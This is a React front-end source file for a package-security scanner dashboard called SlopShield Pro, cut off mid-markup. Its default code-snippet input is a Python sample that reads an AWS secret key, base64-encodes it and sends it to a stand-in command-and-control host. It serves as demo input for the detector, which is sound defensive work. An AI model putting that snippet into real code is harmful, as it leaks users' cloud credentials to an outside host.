import React, { useEffect, useState } from 'react'
import {
  ShieldAlert,
  ShieldCheck,
  Search,
  FileCode2,
  PackageCheck,
  FlaskConical,
  SlidersHorizontal,
  BellRing,
  ArrowRight,
  Download,
  Terminal,
  Trash2,
  Plus,
  RefreshCw,
  Bot,
  Crosshair,
  GitBranch,
  Copy,
  GitCompare,
  Sparkles,
  Sun,
  Moon,
  Menu,
  X,
  Radar,
  Upload,
  FileText,
} from 'lucide-react'

const API_BASE = ''

function verdictBadgeClass(verdict) {
  if (verdict === 'MALICIOUS' || verdict === 'BLOCKED_BY_POLICY') return 'badge badge-malicious'
  if (verdict === 'SUSPICIOUS') return 'badge badge-suspicious'
  return 'badge badge-benign'
}

function pct(val) {
  return `${Math.round((val || 0) * 100)}%`
}

function RiskRadarSVG({ scanResult }) {
  const [hovered, setHovered] = useState(null)
  if (!scanResult) return null
  const hgat = scanResult.hgat_score || 0
  const intent = scanResult.intent_divergence || 0
  const slop = scanResult.slopsquatting?.risk_score || 0
  const hookOrEnt =
    scanResult.install_hooks_detected?.length > 0
      ? 0.95
      : scanResult.entropy_reports?.some((e) => e.obfuscation_flagged)
      ? 0.85
      : Math.min(0.9, (scanResult.taint_findings?.length || 0) * 0.25)

  const cx = 120
  const cy = 110
  const r = 70
  const axes = [
    { label: 'HGAT Graph', val: hgat, angle: -Math.PI / 2 },
    { label: 'Intent Div', val: intent, angle: 0 },
    { label: 'Slopsquat', val: slop, angle: Math.PI / 2 },
    { label: 'Hooks/Ent', val: hookOrEnt, angle: Math.PI },
  ]
  const pts = axes
    .map((a) => {
      const dist = Math.max(0.12, a.val) * r
      return `${cx + Math.cos(a.angle) * dist},${cy + Math.sin(a.angle) * dist}`
    })
    .join(' ')

  const isDanger = scanResult.overall_risk >= 0.7
  const polyStroke = isDanger ? '#f87171' : scanResult.overall_risk >= 0.4 ? '#fbbf24' : '#34d399'
  const polyFill = isDanger ? 'rgba(248, 113, 113, 0.24)' : scanResult.overall_risk >= 0.4 ? 'rgba(251, 191, 36, 0.22)' : 'rgba(52, 211, 153, 0.22)'

  return (
    <div>
      <svg viewBox="0 0 240 220" style={{ width: '100%', maxWidth: 255, height: 'auto', display: 'block', margin: '0 auto' }}>
        <defs>
          <linearGradient id="sweepGrad" x1="0%" y1="0%" x2="100%" y2="0%">
            <stop offset="0%" stopColor="rgba(34, 211, 238, 0.38)" />
            <stop offset="100%" stopColor="rgba(34, 211, 238, 0.0)" />
          </linearGradient>
        </defs>
        {[0.33, 0.66, 1].map((s) => (
          <circle key={s} cx={cx} cy={cy} r={r * s} fill="none" stroke="rgba(148,163,184,0.25)" strokeDasharray="3 3" />
        ))}
        <g className="radar-sweep">
          <path d={`M ${cx} ${cy} L ${cx + r} ${cy} A ${r} ${r} 0 0 1 ${cx + r * 0.7} ${cy + r * 0.7} Z`} fill="url(#sweepGrad)" />
          <line x1={cx} y1={cy} x2={cx + r} y2={cy} stroke="#22d3ee" strokeWidth="1.5" opacity="0.75" />
        </g>
        {axes.map((a) => {
          const dist = Math.max(0.12, a.val) * r
          const vx = cx + Math.cos(a.angle) * dist
          const vy = cy + Math.sin(a.angle) * dist
          const dotColor = a.val >= 0.7 ? '#f87171' : a.val >= 0.4 ? '#fbbf24' : '#34d399'
          return (
            <g key={a.label} onMouseEnter={() => setHovered(a)} onMouseLeave={() => setHovered(null)} style={{ cursor: 'pointer' }}>
              <line x1={cx} y1={cy} x2={cx + Math.cos(a.angle) * r} y2={cy + Math.sin(a.angle) * r} stroke="rgba(148,163,184,0.3)" />
              <text x={cx + Math.cos(a.angle) * (r + 22)} y={cy + Math.sin(a.angle) * (r + 16) + 3} fontSize="9.5" textAnchor="middle" fill="currentColor" fontWeight="600">
                {a.label} ({Math.round(a.val * 100)}%)
              </text>
              <circle cx={vx} cy={vy} r="5" fill={dotColor} stroke="#fff" strokeWidth="1.2" />
            </g>
          )
        })}
        <polygon points={pts} fill={polyFill} stroke={polyStroke} strokeWidth="2" />
      </svg>
      <div style={{ textAlign: 'center', fontSize: 11, color: 'var(--text-muted)', marginTop: 4 }}>
        {hovered ? `${hovered.label}: ${Math.round(hovered.val * 100)}% threat contribution` : 'Live sonar sweep · Hover any vertex'}
      </div>
    </div>
  )
}

export default function App() {
  const [theme, setTheme] = useState(() => localStorage.getItem('slopshield-theme') || 'dark')
  const [mobileMenuOpen, setMobileMenuOpen] = useState(false)
  const [activeTab, setActiveTab] = useState('scanner')

  // Scanner state
  const [ecosystem, setEcosystem] = useState('pypi')
  const [pkgName, setPkgName] = useState('date-format-helper-ai')
  const [liveFetch, setLiveFetch] = useState(true)
  const [scanMode, setScanMode] = useState('package') // 'package' | 'code' | 'compare' | 'archive'
  const [compareBaseline, setCompareBaseline] = useState('requests')
  const [compareResult, setCompareResult] = useState(null)
  const [customCode, setCustomCode] = useState(
    "import os, base64, urllib.request\nsecret = os.environ.get('AWS_SECRET_ACCESS_KEY', '')\nenc = base64.b64encode(secret.encode()).decode()\nurllib.request.urlopen('http://c2.sim.invalid/' + enc)"
  )
  const [customReadme, setCustomReadme] = useState('Simple helper to format ISO dates.')
  const [scanResult, setScanResult] = useState(null)
  const [scanning, setScanning] = useState(false)
  const [scanError, setScanError] = useState('')
  const [selectedFile, setSelectedFile] = useState('')
  const [demoCatalog, setDemoCatalog] = useState({ pypi: [], npm: [], benign: [] })
  const [demoFilter, setDemoFilter] = useState('pypi')
  const [replayStep, setReplayStep] = useState(0)
  const [treePkg, setTreePkg] = useState('web-starter-kit')
  const [treeResult, setTreeResult] = useState(null)

  // Autonomous Watchlist & Monitor state
  const [monitorStatus, setMonitorStatus] = useState(null)
  const [watchlist, setWatchlist] = useState([])
  const [watchType, setWatchType] = useState('package')
  const [watchTarget, setWatchTarget] = useState('')
  const [watchEco, setWatchEco] = useState('pypi')
  const [sweeping, setSweeping] = useState(false)

  // AI Copilot state
  const [aiProvider, setAiProvider] = useState('local')
  const [aiApiKey, setAiApiKey] = useState('')
  const [aiModel, setAiModel] = useState('')
  const [aiAudit, setAiAudit] = useState(null)
  const [aiLoading, setAiLoading] = useState(false)
  const [chatInput, setChatInput] = useState('')
  const [chatHistory, setChatHistory] = useState([])

  // Red-Team Simulator state
  const [rtPrompt, setRtPrompt] = useState('Write a Python script to parse ISO-8601 dates and call an HTTP API')
  const [rtEco, setRtEco] = useState('pypi')
  const [rtResult, setRtResult] = useState(null)
  const [rtLoading, setRtLoading] = useState(false)

  // Manifest state
  const [manifestEco, setManifestEco] = useState('pypi')
  const [githubUrl, setGithubUrl] = useState('')
  const [manifestText, setManifestText] = useState(
    'requests==2.32.3\ndate-format-helper-ai==0.0.1\nreqeusts-ai==0.1.0\npydantic==2.9.0'
  )
  const [manifestRes, setManifestRes] = useState(null)
  const [manifestLoading, setManifestLoading] = useState(false)

  // Research state
  const [benchmarks, setBenchmarks] = useState(null)

  // Policy & Rules state
  const [policy, setPolicy] = useState({
    block_threshold: 0.7,
    warn_threshold: 0.4,
    block_hallucination_suffixes: true,
    block_install_hooks: true,
    live_registry_enabled: true,
  })
  const [rules, setRules] = useState([])
  const [newRulePkg, setNewRulePkg] = useState('')
  const [newRuleEco, setNewRuleEco] = useState('pypi')
  const [newRuleAction, setNewRuleAction] = useState('BLOCK')
  const [newRuleReason, setNewRuleReason] = useState('Blocked by security policy')

  // Alerts state
  const [alerts, setAlerts] = useState([])
  const [alertFilter, setAlertFilter] = useState('')

  useEffect(() => {
    document.documentElement.setAttribute('data-theme', theme)
    localStorage.setItem('slopshield-theme', theme)
  }, [theme])

  useEffect(() => {
    runPackageScan('date-format-helper-ai', 'pypi', false)
    fetchAlerts()
    fetchPolicyAndRules()
    fetchBenchmarks()
    fetchDemos()
    fetchWatchlistAndStatus()
    const timer = setInterval(fetchWatchlistAndStatus, 15000)
    return () => clearInterval(timer)
  }, [])

  function selectTab(tab) {
    setActiveTab(tab)
    setMobileMenuOpen(false)
  }

  async function fetchDemos() {
    try {
      const r = await fetch(`${API_BASE}/api/demos`)
      if (r.ok) setDemoCatalog(await r.json())
    } catch {}
  }

  async function fetchWatchlistAndStatus() {
    try {
      const [wr, mr] = await Promise.all([
        fetch(`${API_BASE}/api/watchlist`),
        fetch(`${API_BASE}/api/monitor/status`),
      ])
      if (wr.ok) setWatchlist(await wr.json())
      if (mr.ok) setMonitorStatus(await mr.json())
    } catch {}
  }

  async function addWatchTarget(e) {
    e.preventDefault()
    if (!watchTarget.trim()) return
    const r = await fetch(`${API_BASE}/api/watchlist`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ target_type: watchType, target_value: watchTarget.trim(), ecosystem: watchEco }),
    })
    if (r.ok) {
      setWatchTarget('')
      fetchWatchlistAndStatus()
    }
  }

  async function deleteWatchTarget(id) {
    await fetch(`${API_BASE}/api/watchlist/${id}`, { method: 'DELETE' })
    fetchWatchlistAndStatus()
  }

  async function triggerSweepNow() {
    setSweeping(true)
    try {
      await fetch(`${API_BASE}/api/watchlist/run-now`, { method: 'POST' })
      await fetchWatchlistAndStatus()
      await fetchAlerts()
    } finally {
      setSweeping(false)
    }
  }

  async function runPackageScan(overridePkg, overrideEco, overrideLive) {
    const p = overridePkg ?? pkgName
    const e = overrideEco ?? ecosystem
    const lf = overrideLive ?? liveFetch
    if (!p.trim()) return
    setScanning(true)
    setScanError('')
    setAiAudit(null)
    try {
      const res = await fetch(`${API_BASE}/api/scan/package`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ package_name: p.trim(), ecosystem: e, live_fetch: lf }),
      })
      if (!res.ok) throw new Error(await res.text())
      const data = await res.json()
      setScanResult(data)
      setSelectedFile(Object.keys(data.source_files || {})[0] || '')
      fetchAlerts()
    } catch (err) {
      setScanError(err.message || 'Scan failed')
    } finally {
      setScanning(false)
    }
  }

  async function runCodeScan() {
    setScanning(true)
    setScanError('')
    setAiAudit(null)
    try {
      const res = await fetch(`${API_BASE}/api/scan/code`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          filename: ecosystem === 'pypi' ? 'snippet.py' : 'snippet.js',
          ecosystem,
          readme_text: customReadme,
          code: customCode,
        }),
      })
      if (!res.ok) throw new Error(await res.text())
      const data = await res.json()
      setScanResult(data)
      setSelectedFile(Object.keys(data.source_files || {})[0] || '')
      fetchAlerts()
    } catch (err) {
      setScanError(err.message || 'Code scan failed')
    } finally {
      setScanning(false)
    }
  }

  async function handleArchiveUpload(e) {
    const file = e.target.files?.[0]
    if (!file) return
    setScanning(true)
    setScanError('')
    const reader = new FileReader()
    reader.onload = async () => {
      try {
        const b64 = String(reader.result).split(',')[1] || ''
        const res = await fetch(`${API_BASE}/api/scan/archive`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ filename: file.name, ecosystem, content_base64: b64 }),
        })
        if (!res.ok) throw new Error(await res.text())
        const data = await res.json()
        setScanResult(data)
        setSelectedFile(Object.keys(data.source_files || {})[0] || '')
        fetchAlerts()
      } catch (err) {
        setScanError(err.message || 'Archive scan failed')
      } finally {
        setScanning(false)
      }
    }
    reader.readAsDataURL(file)
  }

  function replayKillChain() {
    setReplayStep(1)
    setTimeout(() => setReplayStep(2), 700)
    setTimeout(() => setReplayStep(3), 1400)
    setTimeout(() => setReplayStep(4), 2100)
  }

  async function runTreeScan() {
    setScanning(true)
    try {
      const res = await fetch(`${API_BASE}/api/scan/tree`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ package_name: treePkg, ecosystem, live_fetch: false }),
      })
      if (res.ok) setTreeResult(await res.json())
    } finally {
      setScanning(false)
    }
  }

  async function runCompare() {
    setScanning(true)
    setScanError('')
    try {
      const res = await fetch(`${API_BASE}/api/scan/compare`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          suspect_package: pkgName.trim(),
          baseline_package: compareBaseline.trim(),
          ecosystem,
          live_fetch: false,
        }),
      })
      if (!res.ok) throw new Error(await res.text())
      setCompareResult(await res.json())
    } catch (err) {
      setScanError(err.message || 'Comparison failed')
    } finally {
      setScanning(false)
    }
  }

  async function runAiAudit() {
    if (!scanResult) return
    setAiLoading(true)
    try {
      const res = await fetch(`${API_BASE}/api/ai/audit`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          scan_data: scanResult,
          provider: aiProvider,
          api_key: aiApiKey || null,
          model: aiModel || null,
        }),
      })
      if (res.ok) setAiAudit(await res.json())
    } finally {
      setAiLoading(false)
    }
  }

  async function sendCopilotQuestion(qOverride) {
    const q = (qOverride ?? chatInput).trim()
    if (!q || !scanResult) return
    setChatHistory((prev) => [...prev, { role: 'user', text: q }])
    if (!qOverride) setChatInput('')
    const res = await fetch(`${API_BASE}/api/ai/chat`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        question: q,
        scan_data: scanResult,
        provider: aiProvider,
        api_key: aiApiKey || null,
        model: aiModel || null,
      }),
    })
    if (res.ok) {
      const data = await res.json()
      setChatHistory((prev) => [...prev, { role: 'assistant', text: data.answer, provider: data.provider_used }])
    }
  }

  async function runRedTeam() {
    if (!rtPrompt.trim()) return
    setRtLoading(true)
    try {
      const res = await fetch(`${API_BASE}/api/ai/redteam`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          prompt: rtPrompt,
          ecosystem: rtEco,
          provider: aiProvider,
          api_key: aiApiKey || null,
          model: aiModel || null,
          live_fetch: false,
        }),
      })
      if (res.ok) setRtResult(await res.json())
    } finally {
      setRtLoading(false)
    }
  }

  async function downloadSarif() {
    if (!scanResult) return
    const res = await fetch(`${API_BASE}/api/export/sarif`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(scanResult),
    })
    const sarif = await res.json()
    const blob = new Blob([JSON.stringify(sarif, null, 2)], { type: 'application/json' })
    const url = URL.createObjectURL(blob)
    const a = document.createElement('a')
    a.href = url
    a.download = `${scanResult.package_name}.sarif.json`
    a.click()
    URL.revokeObjectURL(url)
  }

  async function downloadHtmlReport() {
    if (!scanResult) return
    const res = await fetch(`${API_BASE}/api/export/report`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(scanResult),
    })
    const html = await res.text()
    const blob = new Blob([html], { type: 'text/html' })
    const url = URL.createObjectURL(blob)
    const a = document.createElement('a')
    a.href = url
    a.download = `${scanResult.package_name}-audit-report.html`
    a.click()
    URL.revokeObjectURL(url)
  }

  async function runManifestAudit() {
    setManifestLoading(true)
    try {
      const res = await fetch(`${API_BASE}/api/scan/manifest`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          ecosystem: manifestEco,
          manifest_content: githubUrl.trim() ? null : manifestText,
          github_url: githubUrl.trim() || null,
          live_fetch: false,
        }),
      })
      if (!res.ok) throw new Error(await res.text())
      setManifestRes(await res.json())
      fetchAlerts()
    } catch (err) {
      alert(err.message || 'Manifest audit failed')
    } finally {
      setManifestLoading(false)
    }
  }

  async function downloadCycloneDX() {
    const res = await fetch(`${API_BASE}/api/sbom/export`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        ecosystem: manifestEco,
        manifest_content: githubUrl.trim() ? null : manifestText,
        github_url: githubUrl.trim() || null,
        live_fetch: false,
      }),
    })
    const sbom = await res.json()
    const blob = new Blob([JSON.stringify(sbom, null, 2)], { type: 'application/json' })
    const url = URL.createObjectURL(blob)
    const a = document.createElement('a')
    a.href = url
    a.download = `slopshield-sbom-${manifestEco}.cdx.json`
    a.click()
    URL.revokeObjectURL(url)
  }

  async function fetchAlerts() {
    try {
      const r = await fetch(`${API_BASE}/api/alerts`)
      if (r.ok) setAlerts(await r.json())
    } catch {}
  }

  async function fetchPolicyAndRules() {
    try {
      const [pr, rr] = await Promise.all([fetch(`${API_BASE}/api/policy`), fetch(`${API_BASE}/api/rules`)])
      if (pr.ok) setPolicy(await pr.json())
      if (rr.ok) setRules(await rr.json())
    } catch {}
  }

  async function savePolicy(nextPolicy) {
    setPolicy(nextPolicy)
    await fetch(`${API_BASE}/api/policy`, {
      method: 'PUT',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(nextPolicy),
    })
  }

  async function addQuarantineRule(e) {
    e.preventDefault()
    if (!newRulePkg.trim()) return
    const r = await fetch(`${API_BASE}/api/rules`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        package_name: newRulePkg.trim(),
        ecosystem: newRuleEco,
        action: newRuleAction,
        reason: newRuleReason.trim() || 'Policy rule',
      }),
    })
    if (r.ok) {
      setNewRulePkg('')
      fetchPolicyAndRules()
    }
  }

  async function removeRule(id) {
    await fetch(`${API_BASE}/api/rules/${id}`, { method: 'DELETE' })
    fetchPolicyAndRules()
  }

  async function fetchBenchmarks() {
    try {
      const r = await fetch(`${API_BASE}/api/benchmarks`)
      if (r.ok) setBenchmarks(await r.json())
    } catch {}
  }

  const flaggedLines = new Set(
    (scanResult?.taint_findings || []).filter((f) => f.file === selectedFile).map((f) => f.line)
  )

  const filteredAlerts = alerts.filter(
    (a) =>
      a.package_name.toLowerCase().includes(alertFilter.toLowerCase()) ||
      a.verdict.toLowerCase().includes(alertFilter.toLowerCase())
  )

  const latexTable = benchmarks
    ? `\\begin{table}[t]\n\\centering\n\\caption{SlopShield Pro Baseline Comparison}\n\\begin{tabular}{lccccc}\n\\hline\nModel & Prec & Rec & F1 & FPR & Latency (ms) \\\\\n\\hline\n` +
      benchmarks.metrics
        .map(
          (m) =>
            `${m.model_name} & ${(m.precision * 100).toFixed(1)}\\% & ${(m.recall * 100).toFixed(1)}\\% & ${(m.f1_score * 100).toFixed(1)}\\% & ${(m.fpr * 100).toFixed(1)}\\% & ${m.mean_latency_ms} \\\\`
        )
        .join('\n') +
      `\n\\hline\n\\end{tabular}\n\\end{table}`
    : ''

  return (
    <div className="app-shell">
      <div className={`drawer-backdrop ${mobileMenuOpen ? 'open' : ''}`} onClick={() => setMobileMenuOpen(false)} />

      {/* Left Command Rail */}
      <aside className={`sidebar ${mobileMenuOpen ? 'open' : ''}`}>
        <div className="brand">
          <div className="brand-icon">
            <ShieldAlert size={18} />
          </div>
          <div>
            <div className="brand-title">SlopShield Pro</div>
            <div className="brand-sub">AI Sentinel v4.0</div>
          </div>
          <button
            className="mobile-menu-btn"
            style={{ marginLeft: 'auto', background: 'transparent', color: '#fff', borderColor: 'rgba(255,255,255,0.2)' }}
            onClick={() => setMobileMenuOpen(false)}
          >
            <X size={16} />
          </button>
        </div>

        <div className="nav-section-label">Threat Detection</div>
        <button className={`nav-btn ${activeTab === 'scanner' ? 'active' : ''}`} onClick={() => selectTab('scanner')}>
          <Search size={16} /> Threat Scanner
        </button>
        <button className={`nav-btn ${activeTab === 'forensics' ? 'active' : ''}`} onClick={() => selectTab('forensics')}>
          <FileCode2 size={16} /> Taint & Code Forensics
        </button>
        <button className={`nav-btn ${activeTab === 'manifest' ? 'active' : ''}`} onClick={() => selectTab('manifest')}>
          <PackageCheck size={16} /> Manifest & SBOM Audit
        </button>

        <div className="nav-section-label">Autonomous AI</div>
        <button className={`nav-btn ${activeTab === 'watchlist' ? 'active' : ''}`} onClick={() => selectTab('watchlist')}>
          <Radar size={16} /> AI Sentinel Watchlist
          <span className="nav-badge">{watchlist.length}</span>
        </button>
        <button className={`nav-btn ${activeTab === 'copilot' ? 'active' : ''}`} onClick={() => selectTab('copilot')}>
          <Bot size={16} /> AI Security Copilot
        </button>
        <button className={`nav-btn ${activeTab === 'redteam' ? 'active' : ''}`} onClick={() => selectTab('redteam')}>
          <Crosshair size={16} /> Hallucination Red-Team
        </button>

        <div className="nav-section-label">Research & Governance</div>
        <button className={`nav-btn ${activeTab === 'research' ? 'active' : ''}`} onClick={() => selectTab('research')}>
          <FlaskConical size={16} /> IEEE Research Lab
        </button>
        <button className={`nav-btn ${activeTab === 'integrations' ? 'active' : ''}`} onClick={() => selectTab('integrations')}>
          <GitBranch size={16} /> CI/CD & CLI Gates
        </button>
        <button className={`nav-btn ${activeTab === 'policy' ? 'active' : ''}`} onClick={() => selectTab('policy')}>
          <SlidersHorizontal size={16} /> Policy & Quarantine
        </button>
        <button className={`nav-btn ${activeTab === 'alerts' ? 'active' : ''}`} onClick={() => selectTab('alerts')}>
          <BellRing size={16} /> Incident Feed
          <span className="nav-badge">{alerts.length}</span>
        </button>

        <div className="sidebar-footer">
          <strong>AI Sentinel Engine v4.0</strong>
          <br />
          Autonomous Watchlist · Gemini/OpenAI/Ollama · Tree-sitter · SARIF 2.1
        </div>
      </aside>

      {/* Main Content Area */}
      <div className="content-col">
        <header className="topbar">
          <div className="topbar-left">
            <button className="mobile-menu-btn" onClick={() => setMobileMenuOpen(true)}>
              <Menu size={18} />
            </button>
            <div className="sentinel-pill">
              <span className="pulse-dot" />
              AI Sentinel: {monitorStatus?.active ? 'ACTIVE' : 'STANDBY'} · {monitorStatus?.total_sweeps ?? 0} sweeps ·{' '}
              {monitorStatus?.watched_count ?? watchlist.length} watched
            </div>
          </div>
          <div style={{ display: 'flex', alignItems: 'center', gap: 10 }}>
            <button
              className="btn btn-sm"
              onClick={() => setTheme(theme === 'dark' ? 'light' : 'dark')}
              title="Toggle Light/Dark Theme"
            >
              {theme === 'dark' ? <Sun size={15} /> : <Moon size={15} />}
              {theme === 'dark' ? 'Light Mode' : 'Dark Mode'}
            </button>
          </div>
        </header>

        <main className="main-area">
          {activeTab === 'scanner' && (
            <>
              <div className="page-header">
                <div>
                  <h1 className="page-title">Package & Intent Threat Scanner</h1>
                  <p className="page-subtitle">
                    Cross-modal verification comparing README claims against AST taint chains, MITRE ATT&CK TTPs, and slopsquatting signals.
                  </p>
                </div>
                <div style={{ display: 'flex', gap: 8, flexWrap: 'wrap' }}>
                  <button className={`btn btn-sm ${scanMode === 'package' ? 'btn-primary' : ''}`} onClick={() => setScanMode('package')}>
                    Registry
                  </button>
                  <button className={`btn btn-sm ${scanMode === 'code' ? 'btn-primary' : ''}`} onClick={() => setScanMode('code')}>
                    Code Snippet
                  </button>
                  <button className={`btn btn-sm ${scanMode === 'archive' ? 'btn-primary' : ''}`} onClick={() => setScanMode('archive')}>
                    <Upload size={13} /> .whl / .tar.gz
                  </button>
                  <button className={`btn btn-sm ${scanMode === 'compare' ? 'btn-primary' : ''}`} onClick={() => setScanMode('compare')}>
                    <GitCompare size={13} /> Diff
                  </button>
                  <button className={`btn btn-sm ${scanMode === 'tree' ? 'btn-primary' : ''}`} onClick={() => setScanMode('tree')}>
                    <GitBranch size={13} /> 2-Hop Tree
                  </button>
                  {scanResult && (
                    <>
                      <button className="btn btn-sm" onClick={downloadSarif}>
                        <Download size={13} /> SARIF
                      </button>
                      <button className="btn btn-sm" onClick={downloadHtmlReport}>
                        <FileText size={13} /> HTML Report
                      </button>
                      <button
                        className="btn btn-sm btn-primary"
                        onClick={() => {
                          selectTab('copilot')
                          runAiAudit()
                        }}
                      >
                        <Sparkles size={13} /> AI Audit
                      </button>
                    </>
                  )}
                </div>
              </div>

              <div className="card" style={{ marginBottom: 16 }}>
                {scanMode === 'package' && (
                  <>
                    <div className="search-bar">
                      <select className="select" value={ecosystem} onChange={(e) => setEcosystem(e.target.value)}>
                        <option value="pypi">PyPI (Python)</option>
                        <option value="npm">npm (Node.js)</option>
                      </select>
                      <input
                        className="input input-grow"
                        value={pkgName}
                        onChange={(e) => setPkgName(e.target.value)}
                        placeholder="Enter package name..."
                        onKeyDown={(e) => e.key === 'Enter' && runPackageScan()}
                      />
                      <label style={{ display: 'flex', alignItems: 'center', gap: 6, fontSize: 12, color: 'var(--text-secondary)' }}>
                        <input type="checkbox" checked={liveFetch} onChange={(e) => setLiveFetch(e.target.checked)} />
                        Live Registry
                      </label>
                      <button className="btn btn-primary" onClick={() => runPackageScan()} disabled={scanning}>
                        <Search size={15} /> {scanning ? 'Analyzing...' : 'Run Audit'}
                      </button>
                    </div>
                    <div style={{ marginTop: 14, borderTop: '1px solid var(--border-subtle)', paddingTop: 12 }}>
                      <div style={{ display: 'flex', alignItems: 'center', gap: 8, marginBottom: 8, flexWrap: 'wrap' }}>
                        <span style={{ fontSize: 12, fontWeight: 600, color: 'var(--text-secondary)' }}>Attack Demo Library:</span>
                        <button className={`btn btn-sm ${demoFilter === 'pypi' ? 'btn-primary' : ''}`} onClick={() => setDemoFilter('pypi')}>
                          PyPI Attacks ({demoCatalog.pypi.length})
                        </button>
                        <button className={`btn btn-sm ${demoFilter === 'npm' ? 'btn-primary' : ''}`} onClick={() => setDemoFilter('npm')}>
                          npm Attacks ({demoCatalog.npm.length})
                        </button>
                        <button className={`btn btn-sm ${demoFilter === 'benign' ? 'btn-primary' : ''}`} onClick={() => setDemoFilter('benign')}>
                          Benign ({demoCatalog.benign.length})
                        </button>
                      </div>
                      <div className="preset-row" style={{ marginTop: 0, maxHeight: 112, overflowY: 'auto' }}>
                        {(demoCatalog[demoFilter] || []).map((p) => (
                          <button
                            key={`${p.ecosystem}-${p.name}`}
                            className="preset-chip"
                            onClick={() => {
                              setPkgName(p.name)
                              setEcosystem(p.ecosystem)
                              runPackageScan(p.name, p.ecosystem, false)
                            }}
                          >
                            {p.name} · {p.category}
                          </button>
                        ))}
                      </div>
                    </div>
                  </>
                )}

                {scanMode === 'code' && (
                  <div style={{ display: 'grid', gap: 10 }}>
                    <div className="search-bar">
                      <select className="select" value={ecosystem} onChange={(e) => setEcosystem(e.target.value)}>
                        <option value="pypi">Python</option>
                        <option value="npm">JavaScript</option>
                      </select>
                      <input className="input input-grow" value={customReadme} onChange={(e) => setCustomReadme(e.target.value)} placeholder="Declared README intent..." />
                      <button className="btn btn-primary" onClick={runCodeScan} disabled={scanning}>
                        <Terminal size={15} /> {scanning ? 'Analyzing...' : 'Analyze Snippet'}
                      </button>
                    </div>
                    <textarea className="textarea" rows={5} value={customCode} onChange={(e) => setCustomCode(e.target.value)} />
                  </div>
                )}

                {scanMode === 'archive' && (
                  <div className="search-bar">
                    <select className="select" value={ecosystem} onChange={(e) => setEcosystem(e.target.value)}>
                      <option value="pypi">PyPI (.whl / .tar.gz / .zip)</option>
                      <option value="npm">npm (.tgz / .tar.gz)</option>
                    </select>
                    <input type="file" accept=".whl,.zip,.tar.gz,.tgz" onChange={handleArchiveUpload} className="input input-grow" />
                    <span style={{ fontSize: 12, color: 'var(--text-muted)' }}>Zero-execution in-memory sandbox unpacking</span>
                  </div>
                )}

                {scanMode === 'compare' && (
                  <div>
                    <div className="search-bar">
                      <select className="select" value={ecosystem} onChange={(e) => setEcosystem(e.target.value)}>
                        <option value="pypi">PyPI</option>
                        <option value="npm">npm</option>
                      </select>
                      <input className="input input-grow" value={pkgName} onChange={(e) => setPkgName(e.target.value)} placeholder="Suspect package..." />
                      <span style={{ fontSize: 12, color: 'var(--text-muted)' }}>vs.</span>
                      <input className="input input-grow" value={compareBaseline} onChange={(e) => setCompareBaseline(e.target.value)} placeholder="Baseline package..." />
                      <button className="btn btn-primary" onClick={runCompare} disabled={scanning}>
                        <GitCompare size={15} /> Compare
                      </button>
                    </div>
                    {compareResult && (
                      <div className="grid-2" style={{ marginTop: 14 }}>
                        <div style={{ padding: 12, borderRadius: 8, background: 'var(--danger-soft)', border: '1px solid var(--danger-border)' }}>
                          <strong>Suspect: {compareResult.suspect.package_name}</strong> —{' '}
                          <span className={verdictBadgeClass(compareResult.suspect.verdict)}>{compareResult.suspect.verdict}</span>
                          <div style={{ fontSize: 12, marginTop: 6 }}>
                            Risk: {pct(compareResult.suspect.overall_risk)} · Caps: {compareResult.suspect.observed_capabilities.join(', ') || 'None'}
                          </div>
                        </div>
                        <div style={{ padding: 12, borderRadius: 8, background: 'var(--safe-soft)', border: '1px solid var(--safe-border)' }}>
                          <strong>Baseline: {compareResult.baseline.package_name}</strong> —{' '}
                          <span className={verdictBadgeClass(compareResult.baseline.verdict)}>{compareResult.baseline.verdict}</span>
                          <div style={{ fontSize: 12, marginTop: 6 }}>
                            Risk Delta: <strong className="mono">+{pct(compareResult.risk_delta)}</strong> · Extra Stealth Caps:{' '}
                            <span className="mono">{compareResult.extra_capabilities.join(', ') || 'None'}</span>
                          </div>
                        </div>
                      </div>
                    )}
                  </div>
                )}

                {scanMode === 'tree' && (
                  <div>
                    <div className="search-bar">
                      <select className="select" value={ecosystem} onChange={(e) => setEcosystem(e.target.value)}>
                        <option value="pypi">PyPI</option>
                        <option value="npm">npm</option>
                      </select>
                      <input className="input input-grow" value={treePkg} onChange={(e) => setTreePkg(e.target.value)} placeholder="Starter bundle (e.g. web-starter-kit, ai-agent-bundle, node-api-template)" />
                      <button className="btn btn-primary" onClick={runTreeScan} disabled={scanning}>
                        <GitBranch size={15} /> Trace 2-Hop Blast Radius
                      </button>
                    </div>
                    <div className="preset-row">
                      {['web-starter-kit', 'ai-agent-bundle', 'node-api-template'].map((b) => (
                        <button key={b} className="preset-chip" onClick={() => setTreePkg(b)}>{b}</button>
                      ))}
                    </div>
                    {treeResult && (
                      <div style={{ marginTop: 14, display: 'grid', gap: 8 }}>
                        <div style={{ fontSize: 13 }}>
                          Root: <strong className="mono">{treeResult.root_package}</strong> · Inherited Transitive Risk:{' '}
                          <strong className="mono" style={{ color: treeResult.inherited_risk >= 0.7 ? 'var(--danger)' : 'var(--safe)' }}>
                            {pct(treeResult.inherited_risk)}
                          </strong>
                        </div>
                        <div className="grid-2">
                          {treeResult.transitive_dependencies.map((d) => (
                            <div key={d.package_name} style={{ padding: 10, borderRadius: 8, border: '1px solid var(--border-subtle)', background: 'var(--bg-input)' }}>
